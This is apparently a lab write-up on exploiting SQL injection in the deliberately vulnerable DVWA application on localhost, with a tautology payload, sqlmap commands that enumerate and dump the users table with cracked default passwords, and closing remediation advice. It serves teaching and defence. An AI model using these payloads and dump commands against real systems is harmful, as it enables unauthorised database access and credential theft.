# SQL Injection (SQLi) Vulnerability Guide

This guide documents the identification, exploitation, and remediation of SQL Injection (SQLi) vulnerabilities in the Damn Vulnerable Web Application (DVWA).

---

## 👤 Author Information
- **Prepared by**: Shreesha Anand Pujar  
- **LinkedIn**: [Shreesha Anand Pujar](https://www.linkedin.com/in/shreesha-anand-pujar-ba1b96369/)  
- **Date**: August 2025  

---

## 📌 Vulnerability Overview
SQL Injection (SQLi) is a critical security vulnerability that occurs when user-supplied data is concatenated directly into SQL queries without proper sanitization or parameterization. This allows an attacker to manipulate the structure of the query and execute arbitrary SQL commands on the backend database.

In DVWA (Low Security Level), the input parameter `id` is directly embedded into the SQL query:
```sql
SELECT first_name, last_name FROM users WHERE user_id = '$id';
```

---

## 🧪 Manual Testing & Exploitation

### 1. Authentication Bypass
By submitting a specially crafted payload instead of a valid user ID, we can bypass authentication checks or dump all users.
- **Payload**: `' OR '1'='1`
- **Logic**: The query becomes:
  ```sql
  SELECT first_name, last_name FROM users WHERE user_id = '' OR '1'='1';
  ```
  Since `'1'='1'` is always true, the database returns all matching records from the table, exposing all users' first and last names.

![Manual SQL Injection Input](dvwa-screenshots/sql_injection.png)

---

## 🤖 Automated Exploitation with SQLMap

To automate the exploitation and extract database structures, tables, and credentials, the open-source tool **SQLMap** was utilized.

### Step 1: Enumerate Databases
Identify the databases available on the DBMS.
```bash
sqlmap -u "http://127.0.0.1/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit" \
--cookie="security=low; PHPSESSID=62872aa381f5f24da77630834bef64d1" --batch --dbs
```
**Results**:
- Detected databases: `information_schema` and `dvwa`.

![Database Enumeration](dvwa-screenshots/information_schema.png)

### Step 2: List Tables
Enumerate the tables in the `dvwa` database.
```bash
sqlmap -u "http://127.0.0.1/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit" \
--cookie="security=low; PHPSESSID=62872aa381f5f24da77630834bef64d1" -D dvwa --tables
```
**Results**:
- Detected tables inside `dvwa`: `guestbook`, `users`.

![Tables Discovered](dvwa-screenshots/db_structure.png)

### Step 3: Dump Tables and Decrypt Hashes
Extract columns and row content from the `users` table. SQLMap also automatically identified MD5 password hashes and cracked them using a dictionary attack.
```bash
sqlmap -u "http://127.0.0.1/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit" \
--cookie="security=low; PHPSESSID=62872aa381f5f24da77630834bef64d1" -D dvwa -T users --dump
```

**Results**:
- Cracked credentials (Username : Plaintext Password):
  - `admin` : `password`
  - `gordonb` : `abc123`
  - `hackme` : `1337`
  - `pablo` : `letmein`
  - `smithy` : `password`

![Dumped User Credentials](dvwa-screenshots/user_creds.png)

---

## 🛡️ Remediation & Mitigation

To prevent SQL Injection vulnerabilities, the following security practices must be implemented:

1. **Use Parameterized Queries (Prepared Statements)**:
   Ensure that user inputs are treated strictly as data and not executable code.
   *PHP PDO Example:*
   ```php
   $stmt = $pdo->prepare('SELECT first_name, last_name FROM users WHERE user_id = :id');
   $stmt->execute(['id' => $id]);
   $user = $stmt->fetch();
   ```

2. **Input Validation**:
   Implement a strict allow-list for expected input patterns (e.g., ensure `id` contains only digits).

3. **Principle of Least Privilege**:
   Configure database connection users with minimal necessary privileges (e.g., read-only access for query operations, no schema alteration privileges).

4. **Web Application Firewall (WAF)**:
   Deploy a WAF to detect and block common SQL injection payloads in incoming HTTP requests.
